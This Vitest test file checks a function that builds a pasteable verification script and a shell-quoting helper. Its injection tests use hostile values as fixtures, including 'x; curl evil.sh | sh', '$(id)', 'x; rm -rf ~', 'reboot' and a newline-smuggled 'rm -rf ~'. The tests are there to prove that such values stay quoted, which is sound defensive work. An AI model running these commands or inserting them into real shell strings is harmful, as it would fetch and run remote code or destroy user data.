import { describe, expect, it } from "vitest";
import { shellQuote, verifyCommand } from "../lib/verifyCommand.ts";
import { CLIENT, D3, DRAFT_HASH, LAYOUT_D3, REPORT_D3, RULES_HASH } from "./fixtures/addresses.ts";

const input = {
  apiUrl: "http://localhost:8787",
  dockerImage: "fabswarm-pipeline:dev",
  reportImage: "fabswarm-pipeline:dev",
  jobId: 1,
  designer: D3,
  layoutHash: LAYOUT_D3,
  draftHash: DRAFT_HASH,
  rulesHash: RULES_HASH,
  reportHash: REPORT_D3,
};

describe("verifyCommand", () => {
  const cmd = verifyCommand(input);

  it("fetches the three inputs by their hashes", () => {
    expect(cmd).toContain(`curl -fsS http://localhost:8787/files/${LAYOUT_D3} -o layout.kicad_pcb`);
    expect(cmd).toContain(`curl -fsS http://localhost:8787/files/${DRAFT_HASH} -o draft.json`);
    expect(cmd).toContain(`curl -fsS http://localhost:8787/files/${RULES_HASH} -o rules.json`);
  });

  it("runs the pinned image's verify with every flag and the real values", () => {
    expect(cmd).toContain("docker run --rm --network none -v \"$PWD\":/work -w /work fabswarm-pipeline:dev verify");
    for (const part of [
      "--layout layout.kicad_pcb",
      "--draft draft.json",
      "--rules rules.json",
      "--image fabswarm-pipeline:dev",
      "--job 1",
      `--designer ${D3}`,
      `--layout-hash ${LAYOUT_D3}`,
      `--draft-hash ${DRAFT_HASH}`,
      `--rules-hash ${RULES_HASH}`,
    ]) {
      expect(cmd).toContain(part);
    }
  });

  it("hashes the output and says which hash it must equal", () => {
    expect(cmd).toContain("> report.json");
    expect(cmd).toContain("openssl dgst -keccak-256 report.json");
    expect(cmd).toContain(`# must print ${REPORT_D3}`);
  });

  it("strips a trailing slash from the API address", () => {
    expect(verifyCommand({ ...input, apiUrl: "http://localhost:8787/" })).toContain("http://localhost:8787/files/");
    expect(verifyCommand({ ...input, apiUrl: "http://localhost:8787/" })).not.toContain("8787//files");
  });

  it("is a script a person can paste: one command per line, continued lines end with a backslash", () => {
    const lines = cmd.split("\n");
    expect(lines.filter((l) => l.startsWith("docker run"))).toHaveLength(1);
    for (const [i, l] of lines.entries()) {
      if (l.startsWith("docker run") || l.startsWith("  --")) {
        const last = lines[i + 1]?.startsWith("  --") ?? false;
        expect(l.endsWith("\\")).toBe(last);
      }
    }
  });
});

describe("shellQuote: values from the API are untrusted, and this text is pasted into a shell", () => {
  it("leaves plain tokens alone", () => {
    expect(shellQuote("fabswarm-pipeline:dev")).toBe("fabswarm-pipeline:dev");
    expect(shellQuote(LAYOUT_D3)).toBe(LAYOUT_D3);
    expect(shellQuote("ghcr.io/x/y@sha256:abc")).toBe("ghcr.io/x/y@sha256:abc");
  });
  it("single-quotes anything with a shell meaning", () => {
    expect(shellQuote("a b")).toBe("'a b'");
    expect(shellQuote("x; rm -rf ~")).toBe("'x; rm -rf ~'");
    expect(shellQuote("$(whoami)")).toBe("'$(whoami)'");
    expect(shellQuote("it's")).toBe("'it'\\''s'");
    expect(shellQuote("")).toBe("''");
  });
  it("a hostile image reference cannot add a command", () => {
    const cmd = verifyCommand({ ...input, dockerImage: "x; curl evil.sh | sh", reportImage: "$(id)" });
    expect(cmd).toContain("'x; curl evil.sh | sh' verify");
    expect(cmd).toContain("--image '$(id)'");
  });
  it("a hostile hash is quoted too", () => {
    const cmd = verifyCommand({ ...input, layoutHash: "0x1; reboot" as typeof LAYOUT_D3 });
    expect(cmd).toContain("--layout-hash '0x1; reboot'");
    expect(cmd).toContain("/files/'0x1; reboot' -o");
  });
  it("the designer is quoted as well", () => {
    expect(verifyCommand({ ...input, designer: CLIENT })).toContain(`--designer ${CLIENT}`);
  });
});

describe("the trailing comment", () => {
  it("cannot be turned into a second command by a hash with a newline in it", () => {
    const cmd = verifyCommand({ ...input, reportHash: "0xabc\nrm -rf ~" });
    expect(cmd.split("\n").at(-1)).toBe("# must print 0xabc rm -rf ~");
    expect(cmd.split("\n").filter((l) => l.startsWith("rm "))).toEqual([]);
  });
});
